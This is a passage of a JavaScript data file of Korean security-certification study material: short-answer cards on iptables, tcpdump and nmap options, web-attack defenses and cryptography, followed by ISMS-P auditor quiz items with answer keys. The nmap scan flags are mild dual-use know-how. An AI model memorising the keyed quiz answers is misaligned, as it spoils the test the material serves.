        "<strong>정답 키워드:</strong> ACCEPT, DROP, REJECT, LOG, RETURN",
        "<strong>출제 형태:</strong> 실기 단답: DROP과 REJECT의 차이(응답 없음 vs 거부 응답), 기본 정책 설정 방법.",
        "<strong>암기 팁:</strong> DROP=무응답(스캔 지연), REJECT=즉시 거부 응답. 서비스 거부감을 줄이려면 REJECT가 낫다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "실기 단답형 용어 (네트워크)",
      "title": "[실기 단답] tcpdump 캡처 옵션",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> -i, -nn, -s 0, -w, -r, -A, -X",
        "<strong>출제 형태:</strong> 실기 단답: 특정 호스트·포트만 저장하는 명령 작성(예: tcpdump -i eth0 -nn 'tcp port 80 and host 10.0.0.5' -w a.pcap).",
        "<strong>암기 팁:</strong> -s 0은 전체 길이 캡처(과거 기본 68바이트 절단 방지). -w는 저장, -r은 읽기다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "실기 단답형 용어 (네트워크)",
      "title": "[실기 단답] nmap 옵션",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> -sS, -sT, -sU, -sV, -O, -p-, -Pn, -T4",
        "<strong>출제 형태:</strong> 실기 단답: SYN 스텔스와 TCP connect 스캔의 차이, 전체 포트 검사 옵션.",
        "<strong>암기 팁:</strong> -sS는 root 필요(로그 적음), -sT는 일반 사용자. -p-는 1~65535 전 범위."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "실기 단답형 용어 (웹/앱)",
      "title": "[실기 단답] SQL Injection 방어",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> PreparedStatement(바인딩 변수)",
        "<strong>출제 형태:</strong> 실기 단답: SQLi 근본 대책 1가지를 쓰라는 문제의 정답 키워드.",
        "<strong>암기 팁:</strong> '입력값 검증'은 보조 수단이다. 코드와 데이터를 분리하는 바인딩이 정답이다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "실기 단답형 용어 (웹/앱)",
      "title": "[실기 단답] XSS 방어",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> 출력 인코딩(HTML·URL·JS 컨텍스트별) + CSP",
        "<strong>출제 형태:</strong> 실기 단답: 저장형 XSS 대응 2가지(출력 인코딩, HttpOnly, CSP, 화이트리스트 검증).",
        "<strong>암기 팁:</strong> 입력 시 필터링보다 '출력 시 인코딩'이 핵심이다. 컨텍스트별로 인코딩 방식이 다르다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "실기 단답형 용어 (웹/앱)",
      "title": "[실기 단답] CSRF 방어",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> CSRF 토큰 + SameSite 쿠키 + Referer 검증",
        "<strong>출제 형태:</strong> 실기 단답: CSRF와 XSS의 차이, 방어 기법 3가지.",
        "<strong>암기 팁:</strong> CSRF는 사용자의 '인증된 브라우저'를 이용한다. 토큰이 세션에 묶여야 유효하다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "실기 단답형 용어 (웹/앱)",
      "title": "[실기 단답] 파일 업로드 방어",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> 확장자 화이트리스트 + MIME 검증 + 실행 권한 제거",
        "<strong>출제 형태:</strong> 실기 단답: 웹셸 업로드를 막는 방법 3가지를 쓰라는 문제.",
        "<strong>암기 팁:</strong> 확장자만 막으면 우회된다. 업로드 디렉터리의 실행 권한 제거가 가장 강력하다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "실기 단답형 용어 (네트워크)",
      "title": "[실기 단답] DDoS 대응",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> Rate Limit, 임계치 기반 차단, CDN·스크러빙, SYN Cookie",
        "<strong>출제 형태:</strong> 실기 단답: 대역폭 소진형과 서비스 마비형(L7) 대응의 차이.",
        "<strong>암기 팁:</strong> L4는 네트워크 장비·ISP 협조, L7은 WAF·캐시·커넥션 타임아웃이 중심이다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "실기 단답형 용어 (네트워크)",
      "title": "[실기 단답] WPA2 4-way handshake",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> PMK → PTK 유도, GTK 전달, MIC 검증",
        "<strong>출제 형태:</strong> 실기 단답: WPA2-PSK 핸드셰이크 4단계와 KRACK 취약점의 의미.",
        "<strong>암기 팁:</strong> PMK는 PSK+SSID+salt에서, PTK는 ANonce·SNonce·MAC으로 만든다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "실기 단답형 용어 (네트워크)",
      "title": "[실기 단답] IPSec ESP vs AH",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> ESP=암호화+무결성(50), AH=무결성만(51)",
        "<strong>출제 형태:</strong> 실기 단답: 두 프로토콜의 제공 기능과 프로토콜 번호, NAT 통과 가능 여부.",
        "<strong>암기 팁:</strong> AH는 IP 헤더 전체를 무결성 보호하므로 NAT를 통과하지 못한다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "실기 단답형 용어 (네트워크)",
      "title": "[실기 단답] SSL/TLS 핸드셰이크",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> ClientHello → ServerHello → 인증서 → 키교환 → Finished",
        "<strong>출제 형태:</strong> 실기 단답: 핸드셰이크 순서와 세션키 합성(ECDHE) 개념, TLS 1.3의 1-RTT.",
        "<strong>암기 팁:</strong> 인증서 검증 → 키 합의 → Finished(암호화 시작) 순서. TLS 1.3은 축약되었다."
      ]
    },
    {
      "type": "term",
      "category": "crypto",
      "category_name": "실기 단답형 용어 (암호학)",
      "title": "[실기 단답] 전자서명 절차",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> 송신자: 해시 → 개인키 서명 / 수신자: 공개키 검증",
        "<strong>출제 형태:</strong> 실기 단답: 서명 생성·검증 순서, 보장 3요소(무결성·인증·부인방지).",
        "<strong>암기 팁:</strong> 기밀성은 보장하지 않는다. 암호화는 수신자 공개키로 별도 수행한다."
      ]
    },
    {
      "type": "term",
      "category": "crypto",
      "category_name": "실기 단답형 용어 (암호학)",
      "title": "[실기 단답] 해시 vs 암호화 vs 인코딩",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> 해시=복호화 불가, 암호화=키로 복호화, 인코딩=형식 변환",
        "<strong>출제 형태:</strong> 실기 단답: 세 개념의 차이와 용도(무결성·기밀성·전송).",
        "<strong>암기 팁:</strong> Base64는 암호화가 아니다. 누구나 디코딩할 수 있다."
      ]
    },
    {
      "type": "term",
      "category": "crypto",
      "category_name": "실기 단답형 용어 (암호학)",
      "title": "[실기 단답] 대칭키 vs 공개키",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> n(n-1)/2 vs 2n 키 개수",
        "<strong>출제 형태:</strong> 실기 계산 문제: 참여자 n명일 때 필요한 키 개수. 대칭키 n(n-1)/2, 공개키 2n.",
        "<strong>암기 팁:</strong> 10명이면 45개 vs 20개. 대칭키가 빠르고, 공개키는 키 배분 문제를 해결한다."
      ]
    },
    {
      "type": "term",
      "category": "law",
      "category_name": "실기 단답형 용어 (포렌식)",
      "title": "[실기 단답] RTO / RPO",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> RTO=복구 시간, RPO=데이터 유실 시점",
        "<strong>출제 형태:</strong> 실기 단답: 두 지표의 정의와 값이 작을수록 비용이 증가한다는 점.",
        "<strong>암기 팁:</strong> RTO=Time(시간), RPO=Point(시점). MTD는 최대 허용 중단 시간이다."
      ]
    },
    {
      "type": "term",
      "category": "law",
      "category_name": "실기 단답형 용어 (포렌식)",
      "title": "[실기 단답] SLE / ALE 계산",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> SLE=자산가치×노출계수, ALE=SLE×ARO",
        "<strong>출제 형태:</strong> 실기 계산 문제: 자산 1억·노출계수 40%·연 2회 발생 → SLE 4천만, ALE 8천만.",
        "<strong>암기 팁:</strong> ALE는 '연간' 손실이다. 대책 비용과 비교해 타당성(ROI)을 판단한다."
      ]
    },
    {
      "type": "term",
      "category": "law",
      "category_name": "실기 단답형 용어 (포렌식)",
      "title": "[실기 단답] 개인정보 유출 신고",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> 72시간 통지, 1천 명 이상 신고",
        "<strong>출제 형태:</strong> 실기 단답: 유출 인지 후 통지 시한과 신고 대상 기관·기준.",
        "<strong>암기 팁:</strong> 기산점은 '인지 시점'이다. 5만 명 이상 민감정보 유출은 조사·신고 요건이 강화된다."
      ]
    },
    {
      "type": "term",
      "category": "law",
      "category_name": "실기 단답형 용어 (포렌식)",
      "title": "[실기 단답] 정보보호 관리체계 PDCA",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> Plan-Do-Check-Act (수립-운영-점검-개선)",
        "<strong>출제 형태:</strong> 실기 단답: ISMS·ISMS-P 인증의 4단계 사이클과 영역별 기준 수(16·64·22).",
        "<strong>암기 팁:</strong> P(정책·위험평가) D(대책 구현) C(내부감사·법적 검토) A(개선)."
      ]
    },
    {
      "type": "term",
      "category": "law",
      "category_name": "실기 단답형 용어 (포렌식)",
      "title": "[실기 단답] 디지털 포렌식 5원칙",
      "badge": "단답형 족보",
      "points": [
        "<strong>정답 키워드:</strong> 정당성·재현성·신속성·연계보관성·무결성",
        "<strong>출제 형태:</strong> 실기 단답: 5원칙 나열과 휘발성 순서(레지스터→RAM→디스크).",
        "<strong>암기 팁:</strong> 연계보관성(Chain of Custody)은 취급자·일시·장소 기록, 무결성은 해시로 증명한다."
      ]
    }
  ]
};

window.ISMSP_AUDITOR_DATA = {
  "title": "ISMS-P 인증심사원 실전 결함판정 퀴즈 (30제) & 인증기준 심층 요약 25선",
  "description": "1영역 관리체계(16개) · 2영역 보호대책(64개) · 3영역 개인정보(22개) 실전 결함판정 시나리오 퀴즈 1·2회(총 30문항) 및 인증기준별 요구사항·결함 판정 포인트 25선",
  "questions": [
    {
      "id": "ismsp_r1_q1",
      "exam": 1,
      "exam_name": "1회 실전 결함판정 모의고사",
      "subject_id": 1,
      "subject_name": "1영역: 관리체계 수립·운영 (16개)",
      "prompt": "[결함 판정] 대규모 전자상거래 기업에서 CISO가 개발본부장(CIO)을 겸직하여 정보시스템 개발 및 인프라 운영 업무를 총괄 관리하도록 발령한 경우 위반되는 인증기준은?",
      "choices": [
        "1.1.3 조직 구성",
        "1.2.1 위험 식별",
        "1.1.4 범위 설정",
        "1.1.2 최고책임자의 지정",
        "1.1.1 경영진의 참여"
      ],
      "answer": 4,
      "explanation": "ISMS-P 1.1.2 및 망법에 따라 일정 규모 이상 기업의 CISO는 회사의 다른 IT 부문 업무(CIO, 개발본부장 등)를 겸직할 수 없습니다."
    },
    {
      "id": "ismsp_r1_q2",
      "exam": 1,
      "exam_name": "1회 실전 결함판정 모의고사",
      "subject_id": 1,
      "subject_name": "1영역: 관리체계 수립·운영 (16개)",
      "prompt": "[결함 판정] 정기 위험평가를 실시하여 위험도를 도출하였으나, 최고경영진이 승인한 수용 가능한 위험 수준(DOA)의 기준치가 정의되어 있지 않아 조치 대상을 객관적으로 선별할 수 없었던 사례가 위반한 기준은?",
      "choices": [
        "1.4.2 관리체계 점검",
        "1.2.1 위험 식별 및 분석",
        "1.2.2 위험 평가 및 대책 수립",
        "1.3.1 보호대책 공유",
        "1.1.1 경영진의 참여"
      ],
      "answer": 3,
      "explanation": "1.2.2 기준에 따라 조직의 환경을 고려하여 경영진이 승인한 DOA(Degree of Acceptance) 기준을 수립하고 이를 초과하는 위험에 대해 대책을 마련해야 합니다."
    },
    {
      "id": "ismsp_r1_q3",
      "exam": 1,
      "exam_name": "1회 실전 결함판정 모의고사",
      "subject_id": 1,
      "subject_name": "1영역: 관리체계 수립·운영 (16개)",
      "prompt": "[결함 판정] 인증심사 범위에 포함된 신규 모바일 앱 서비스와 클라우드 인프라 자산이 자산관리 대장에 누락되어 위험평가 대상에서 제외된 사례가 위반한 기준은?",
      "choices": [
        "1.1.1 경영진의 참여",
        "1.2.2 위험 평가",
        "1.4.1 법적 요구사항 검토",
        "1.1.4 범위 설정",
        "1.3.2 이행점검"
      ],
      "answer": 4,
      "explanation": "1.1.4 기준은 인증 범위 내의 모든 정보자산, 서비스, 네트워크, 개인정보 처리 흐름도를 누락 없이 식별하여 관리체계 범위로 설정하도록 요구합니다."
    },
    {
      "id": "ismsp_r1_q4",
      "exam": 1,
      "exam_name": "1회 실전 결함판정 모의고사",
      "subject_id": 2,
      "subject_name": "2영역: 보호대책 요구사항 (64개)",
      "prompt": "[결함 판정] ISMS-P 2.6.7(접속기록 보관 및 점검) 기준상 5만명 이상의 고유식별정보 또는 민감정보를 처리하는 대규모 개인정보처리시스템의 접속기록 보관 및 점검 요건으로 올바른 것은?",
      "choices": [
        "최소 3년 이상 보관, 연 1회 점검",
        "최소 1년 이상 보관, 월 1회 점검",
        "최소 2년 이상 보관, 반기 1회 점검",
        "최소 2년 이상 보관, 관리계획이 정한 주기로 점검",
        "최소 1년 이상 보관, 분기 1회 점검"
      ],
      "answer": 4,
      "explanation": "안전성 확보조치 기준 제8조에 따라 5만명 이상의 민감정보 또는 고유식별정보 처리 시스템은 접속기록을 2년 이상 보관해야 합니다. 점검은 2026. 11. 1. 시행 개정 고시(제2026-9호) 제8조 제2항에 따라 '월 1회 이상'이라는 숫자 기준이 삭제되고, 접속기록·다운로드 상황을 확인·점검할 주기와 방법, 사후조치절차를 내부 관리계획으로 정해 그에 따라 이행해야 합니다. 〔근거: 「개인정보의 안전성 확보조치 기준」(개인정보보호위원회 고시 제2026-9호) 제8조(2026. 11. 1. 시행)〕"
    },
    {
      "id": "ismsp_r1_q5",
      "exam": 1,
      "exam_name": "1회 실전 결함판정 모의고사",
      "subject_id": 2,
      "subject_name": "2영역: 보호대책 요구사항 (64개)",
      "prompt": "[결함 판정] 관리자 시스템의 초기 패스워드를 'Welcome123!'으로 일괄 부여하고, 최초 로그인 시 패스워드 변경을 강제하지 않아 수개월간 초기 패스워드가 방치된 사례가 위반한 기준은?",
      "choices": [
        "2.7.1 암호정책 적용",
        "2.5.4 비밀번호 관리",
        "2.6.1 네트워크 접근",
        "2.5.2 사용자 인증",
        "2.5.1 사용자 식별"
      ],
      "answer": 2,
      "explanation": "2.5.4 기준에 따라 초기 비밀번호는 최초 접속 시 반드시 변경하도록 강제 통제해야 합니다."
    },
    {
      "id": "ismsp_r1_q6",
      "exam": 1,
      "exam_name": "1회 실전 결함판정 모의고사",
      "subject_id": 2,
      "subject_name": "2영역: 보호대책 요구사항 (64개)",
      "prompt": "[결함 판정] 개발 및 테스트 환경에서 실제 운영 DB의 고객 이름, 휴대폰번호, 주민등록번호 데이터를 마스킹이나 가명처리 없이 그대로 복사하여 사용한 사례가 위반한 기준은?",
      "choices": [
        "2.8.1 보안시스템 개발",
        "2.7.1 암호정책 적용",
        "2.8.5 시험 데이터 보안",
        "2.6.2 개발망/운영망 분리",
        "2.9.1 운영절차 관리"
      ],
      "answer": 3,
      "explanation": "2.8.5(시험 데이터 보안) 기준에 따라 시스템 개발, 테스트 시 원칙적으로 실제 개인정보 사용이 금지되며, 부득이한 경우 가명·익명화 처리를 해야 합니다."
    },
    {
      "id": "ismsp_r1_q7",
      "exam": 1,
      "exam_name": "1회 실전 결함판정 모의고사",
      "subject_id": 2,
      "subject_name": "2영역: 보호대책 요구사항 (64개)",
      "prompt": "[결함 판정] 퇴사자가 발생하였으나 인사팀에서 보안/전산팀으로 통보가 지연되어 퇴사한 지 2주가 지난 직원의 사내 인트라넷 및 VPN 계정이 여전히 활성화되어 있던 사례가 위반한 기준은?",
      "choices": [
        "2.2.3 퇴직 및 직무변경",
        "2.1.2 조직 구성",
        "2.5.1 사용자 식별",
        "2.6.1 네트워크 접근",
        "2.3.1 외주용역 보안"
      ],
      "answer": 1,
      "explanation": "2.2.3(퇴직 및 직무변경) 기준에 따라 퇴직 시 정보자산 반납 및 모든 접근 권한의 즉시 회수/비활성화가 이루어져야 합니다."
    },
    {
      "id": "ismsp_r1_q8",
      "exam": 1,
      "exam_name": "1회 실전 결함판정 모의고사",
      "subject_id": 2,
      "subject_name": "2영역: 보호대책 요구사항 (64개)",
      "prompt": "[결함 판정] 운영 데이터베이스에 저장된 주민등록번호와 비밀번호를 평문(Plaintext)으로 저장하여 보관하고 있던 사례가 위반한 기준은?",
      "choices": [
        "2.8.4 보안성 검토",
        "2.6.2 개발/운영 분리",
        "2.9.2 성능 및 용량 관리",
        "2.5.4 비밀번호 관리",
        "2.7.1 암호정책 적용"
      ],
      "answer": 5,
      "explanation": "2.7.1(암호정책 적용) 기준에 따라 고유식별정보와 비밀번호(일방향 해시)는 저장 시 반드시 안전한 알고리즘으로 암호화하여야 합니다."
    },
    {
      "id": "ismsp_r1_q9",
      "exam": 1,
      "exam_name": "1회 실전 결함판정 모의고사",
      "subject_id": 3,
      "subject_name": "3영역: 개인정보 처리단계별 (22개)",
      "prompt": "[결함 판정] 회원가입 웹페이지에서 마케팅 활용 목적의 '생년월일'과 '관심사'를 필수항목으로 지정하고 미동의 시 기본 회원가입을 거부한 사례가 위반한 기준은?",
      "choices": [
        "3.3.1 제3자 제공",
        "3.1.1 수집 동의 기준",
        "3.2.1 개인정보 현황 관리",
        "3.1.2 수집 제한 및 최소 수집",
        "3.5.1 권리 보장"
      ],
      "answer": 4,
      "explanation": "3.1.2 기준에 따라 선택항목 미제공을 이유로 기본 서비스 제공을 거부할 수 없습니다."
    },
    {
      "id": "ismsp_r1_q10",
      "exam": 1,
      "exam_name": "1회 실전 결함판정 모의고사",
      "subject_id": 3,
      "subject_name": "3영역: 개인정보 처리단계별 (22개)",
      "prompt": "[결함 판정] 보유기간(3년)이 도래한 이벤트 참여자 개인정보를 파기하지 않고 향후 마케팅 홍보에 재사용하기 위해 운영 DB에 방치한 사례가 위반한 기준은?",
      "choices": [
        "3.2.2 개인정보 품질 관리",
        "3.4.1 개인정보 파기",
        "3.1.1 수집 동의 기준",
        "3.3.2 업무 위탁",
        "3.5.2 정보주체 통지"
      ],
      "answer": 2,
      "explanation": "3.4.1 기준에 따라 보유기간 경과 또는 처리 목적 달성 시 지체 없이(5일 이내) 복구 불가능한 방법으로 영구 파기해야 합니다."
    },
    {
      "id": "ismsp_r1_q11",
      "exam": 1,
      "exam_name": "1회 실전 결함판정 모의고사",
      "subject_id": 3,
      "subject_name": "3영역: 개인정보 처리단계별 (22개)",
      "prompt": "[결함 판정] 고객 배송 업무를 택배사에 위탁하면서 위탁계약서에 재위탁 제한 및 안전조치 의무 규정을 누락하고, 연 1회 수탁사 관리·감독 점검을 전혀 실시하지 않은 사례가 위반한 기준은?",
      "choices": [
        "3.3.1 개인정보의 제3자 제공",
        "3.4.1 개인정보 파기",
        "3.1.1 수집 동의 기준",
        "3.3.2 업무 위탁에 따른 관리·감독",
        "2.3.1 외주용역 보안"
      ],
      "answer": 4,
      "explanation": "3.3.2 기준에 따라 위탁 계약 시 법정 필수사항(목적, 재위탁 제한, 안전조치)을 문서화하고 연 1회 이상 수탁사의 처리 실태를 정기 점검해야 합니다."
    },
    {
      "id": "ismsp_r1_q12",
      "exam": 1,
      "exam_name": "1회 실전 결함판정 모의고사",
      "subject_id": 3,
      "subject_name": "3영역: 개인정보 처리단계별 (22개)",
      "prompt": "[결함 판정] 정보주체가 자신의 개인정보에 대한 열람 및 삭제를 요구하였으나 정당한 사유나 통지 없이 법정 기한(10일)이 넘도록 아무런 조치를 취하지 않은 사례가 위반한 기준은?",
      "choices": [
        "3.5.1 정보주체 권리보장",
        "3.4.1 개인정보 파기",
        "3.2.1 개인정보 현황 관리",
        "3.1.2 수집 제한",
        "1.4.1 법적 요구사항"
      ],
      "answer": 1,
      "explanation": "3.5.1 기준에 따라 정보주체의 열람, 정정, 삭제 요구에 대해 10일 이내에 조치 결과를 회신하여야 합니다."
    },
    {
      "id": "ismsp_r1_q13",
      "exam": 1,
      "exam_name": "1회 실전 결함판정 모의고사",
      "subject_id": 2,
      "subject_name": "2영역: 보호대책 요구사항 (64개)",
      "prompt": "[결함 판정] 개인정보처리시스템의 서버 접속 로그 파일이 저장된 디렉토리에 대해 백업을 수행하지 않고, 관리자 계정으로 로그 파일을 임의로 삭제하거나 위조할 수 있도록 쓰기 권한이 부여된 사례가 위반한 기준은?",
      "choices": [
        "2.7.2 암호키 관리",
        "2.10.1 침해사고 대응",
        "2.6.7 접속기록 보관 및 점검",
        "2.5.3 특권 계정 관리",
        "2.9.3 백업 및 복구"
      ],
      "answer": 3,
      "explanation": "2.6.7 기준에 따라 접속기록은 위·변조 및 도난, 분실되지 않도록 안전한 별도 저장소에 백업 보관하고 접근 권한을 최소화하여야 합니다."
    },
    {
      "id": "ismsp_r1_q14",
      "exam": 1,
      "exam_name": "1회 실전 결함판정 모의고사",
      "subject_id": 2,
      "subject_name": "2영역: 보호대책 요구사항 (64개)",
      "prompt": "[결함 판정] 전산실 및 통제구역 출입문에 전자식 출입통제 시스템이 설치되어 있으나, 방문자의 출입 수기 대장이 비치되어 있지 않고 출입 로그가 1개월만 보관된 후 삭제된 사례가 위반한 기준은?",
      "choices": [
        "2.4.2 물리적 보호구역 지정",
        "2.2.1 임직원 보안",
        "2.4.4 전산실 보호",
        "2.6.1 네트워크 접근",
        "2.4.1 출입통제"
      ],
      "answer": 5,
      "explanation": "2.4.1(출입통제) 기준에 따라 통제구역에 대한 출입기록은 최소 1년(또는 3년) 이상 보관하고 정기적으로 검토하여야 합니다."
    },
    {
      "id": "ismsp_r1_q15",
      "exam": 1,
      "exam_name": "1회 실전 결함판정 모의고사",
      "subject_id": 3,
      "subject_name": "3영역: 개인정보 처리단계별 (22개)",
      "prompt": "[결함 판정] 개인정보 처리방침에 기재된 수집 항목에는 '이메일'만 명시되어 있으나 실제 회원가입 시 '자택 전화번호'와 '직장명'을 추가 수집하여 처리방침과 실제 처리 현황이 불일치한 사례가 위반한 기준은?",
      "choices": [
        "3.1.2 최소 수집",
        "1.1.4 범위 설정",
        "3.2.1 개인정보 현황 관리",
        "3.1.1 수집 동의 기준",
        "3.5.2 개인정보 처리방침 공개"
      ],
      "answer": 3,
      "explanation": "3.2.1(개인정보 현황 관리) 기준에 따라 개인정보 처리방침 및 내부 관리대장과 실제 시스템에서 수집·이용되는 개인정보 항목은 100% 일치해야 합니다."
    },
    {
      "id": "ismsp_r2_q1",
      "exam": 2,
      "exam_name": "2회 실전 결함판정 모의고사",
      "subject_id": 1,
      "subject_name": "1영역: 관리체계 수립·운영 (16개)",
      "prompt": "[결함 판정] 회사의 내부감사 계획에 따라 ISMS-P 관리체계 내부감사를 실시하였으나, 감사 총괄 책임자로 정보보호최고책임자(CISO)가 임명되어 자신이 수립·운영한 보안 체계를 스스로 점검(자가 감사)한 경우 위반되는 인증기준은?",
      "choices": [
        "1.2.2 위험 평가",
        "1.4.1 법적 요구사항 준수",
        "1.4.2 관리체계 점검",
        "1.3.1 보안 정책 수립",
        "1.1.2 최고책임자의 지정"
      ],
      "answer": 3,
      "explanation": "ISMS-P 1.4.2(관리체계 점검)에 따라 내부감사원은 피감사 조직(부서)과 독립된 인력으로 구성되어 객관적이고 독립적인 감사를 수행해야 합니다. CISO가 주관한 자가 감사는 독립성 결여로 명백한 결함입니다."
    },
    {
      "id": "ismsp_r2_q2",
      "exam": 2,
      "exam_name": "2회 실전 결함판정 모의고사",
      "subject_id": 2,
      "subject_name": "2영역: 보호대책 요구사항 (64개)",
      "prompt": "[결함 판정] 인사 이동으로 인해 개발팀에서 마케팅팀으로 전보된 직원의 형상관리 시스템(Git) 커밋 권한 및 개발 서버 SSH 접속 권한이 2개월이 경과하도록 회수되지 않고 유지된 경우 위반되는 인증기준은?",
      "choices": [
        "2.5.1 사용자 계정 관리",
        "2.5.2 특권 계정 관리",
        "2.6.2 개발망 분리",
        "2.1.1 보안 인력 확보",
        "2.2.3 퇴직 및 직무변경"
      ],
      "answer": 5,
      "explanation": "ISMS-P 2.2.3(퇴직 및 직무변경)에 따라 직원의 퇴직 또는 부서 이동 등 직무 변경 발생 시 즉시 권한을 회수하거나 변경된 직무에 맞게 최소 권한으로 재조정하여야 합니다."
    },
    {
      "id": "ismsp_r2_q3",
      "exam": 2,
      "exam_name": "2회 실전 결함판정 모의고사",
      "subject_id": 2,
      "subject_name": "2영역: 보호대책 요구사항 (64개)",
      "prompt": "[결함 판정] 신규 입사자에게 발급된 시스템 초기 비밀번호가 사원번호와 동일하게 일괄 설정되어 있으며, 시스템 최초 로그인 시 비밀번호 변경을 강제하지 않아 다수의 직원이 초기 비밀번호를 수개월간 그대로 사용 중인 경우 위반되는 인증기준은?",
      "choices": [
        "2.2.1 인적 보안",
        "2.5.4 비밀번호 관리",
        "2.7.2 암호화 적용",
        "2.5.1 사용자 계정 관리",
        "2.6.1 네트워크 접근"
      ],
      "answer": 2,
      "explanation": "ISMS-P 2.5.4(비밀번호 관리)에 따라 초기 임시 비밀번호는 안전하게 발급되어야 하며, 시스템 접속 시 즉시 본인의 비밀번호로 변경하도록 기술적으로 강제해야 합니다."
    },
    {
      "id": "ismsp_r2_q4",
      "exam": 2,
      "exam_name": "2회 실전 결함판정 모의고사",
      "subject_id": 2,
      "subject_name": "2영역: 보호대책 요구사항 (64개)",
      "prompt": "[결함 판정] 애플리케이션 개발자가 긴급 유지보수를 이유로 개인 업무용 PC에서 직접 운영 데이터베이스(Oracle DB)에 GUI 클라이언트로 접속하여 DDL 및 DML(UPDATE, DELETE) 작업을 수행할 수 있도록 방화벽이 개방되어 있는 경우 위반되는 인증기준은?",
      "choices": [
        "2.5.2 특권 계정 관리",
        "2.9.1 운영 절차 관리",
        "2.6.1 네트워크 접근",
        "2.6.2 개발·운영 시스템 분리",
        "2.8.1 개발 보안"
      ],
      "answer": 4,
      "explanation": "ISMS-P 2.6.2(개발·운영 시스템 분리)에 따라 개발망과 운영망은 원칙적으로 분리되어야 하며, 개발자가 운영 DB에 직접 접속하는 것은 엄격히 금지되고 승인된 절차와 결재를 통해서만 접근해야 합니다."
    },
    {
      "id": "ismsp_r2_q5",
      "exam": 2,
      "exam_name": "2회 실전 결함판정 모의고사",
      "subject_id": 2,
      "subject_name": "2영역: 보호대책 요구사항 (64개)",
      "prompt": "[결함 판정] 신규 결제 모듈 기능 테스트를 위해 운영 데이터베이스에서 실제 고객 10만 명의 성명, 주민등록번호, 계좌번호 데이터를 아무런 마스킹이나 가명처리 없이 개발 테스트 서버로 복사하여 테스트에 사용한 경우 위반되는 인증기준은?",
      "choices": [
        "2.8.5 시험 데이터 보안",
        "3.2.3 개인정보 표시제한",
        "2.6.7 접속기록 관리",
        "3.1.2 수집 제한",
        "2.7.1 암호정책 적용"
      ],
      "answer": 1,
      "explanation": "ISMS-P 2.8.5(시험 데이터 보안)에 따라 정보시스템 개발 및 테스트 시 실제 운영 개인정보의 사용은 원칙적으로 금지되며, 불가피한 경우 책임자 승인 하에 가명·익명 처리 또는 더미 데이터를 생성하여 사용해야 합니다."
    },
    {
      "id": "ismsp_r2_q6",
      "exam": 2,
      "exam_name": "2회 실전 결함판정 모의고사",
      "subject_id": 2,
      "subject_name": "2영역: 보호대책 요구사항 (64개)",
      "prompt": "[결함 판정] 서버 전산실(통제구역)에 입주한 외부 유지보수 협력업체 직원이 상주 직원의 동행이나 방문 출입 대장 작성 없이 출입증을 전달받아 단독으로 출입한 사실이 확인된 경우 위반되는 인증기준은?",
      "choices": [
        "2.4.1 출입통제",
        "2.4.2 물리적 보안구역 지정",
        "2.9.1 운영 절차 관리",
        "2.2.2 계약 시 보안요구",
        "2.3.1 자산 식별"
      ],
      "answer": 1,
      "explanation": "ISMS-P 2.4.1(출입통제)에 따라 전산실 등 통제구역에 외부인이 출입할 때에는 반드시 사전 승인을 거치고 출입 대장을 기록하며 보안담당자가 입회·동행하여야 합니다."
    },
    {
      "id": "ismsp_r2_q7",
      "exam": 2,
      "exam_name": "2회 실전 결함판정 모의고사",
      "subject_id": 2,
      "subject_name": "2영역: 보호대책 요구사항 (64개)",
      "prompt": "[결함 판정] 대외 서비스를 제공하는 웹서버에 수개월 전 발표된 원격 코드 실행(RCE) 고위험 보안 취약점이 존재하고 패치 권고가 내려졌음에도, 서비스 중단 우려를 이유로 보안성 검토나 완화 조치 없이 방치된 경우 위반되는 인증기준은?",
      "choices": [
        "2.10.1 보안시스템 운영 및 패치",
        "2.8.4 배포 및 이관 관리",
        "2.3.2 자산 중요도 분류",
        "2.1.2 사고 대응 및 침해대응",
        "2.9.2 변경 관리 및 형상관리"
      ],
      "answer": 1,
      "explanation": "ISMS-P 2.10.1(보안시스템 운영/취약점 점검 및 조치)에 따라 취약점이 공지되거나 점검에서 식별된 경우 보안패치를 신속히 적용하거나 WAF 룰셋 등 대체 완화 대책을 마련해야 합니다."
    },
    {
      "id": "ismsp_r2_q8",
      "exam": 2,
      "exam_name": "2회 실전 결함판정 모의고사",
      "subject_id": 2,
      "subject_name": "2영역: 보호대책 요구사항 (64개)",
      "prompt": "[결함 판정] 코로나19 이후 사내 임직원들의 재택근무를 위해 구축된 원격접속(VPN) 시스템에서 ID와 단일 비밀번호만으로 로그인이 가능하도록 구성되어 있는 경우 위반되는 인증기준은?",
      "choices": [
        "2.6.4 원격접근 통제",
        "2.5.4 비밀번호 관리",
        "2.7.2 암호화 전송",
        "2.6.1 네트워크 접근",
        "2.4.1 물리보안"
      ],
      "answer": 1,
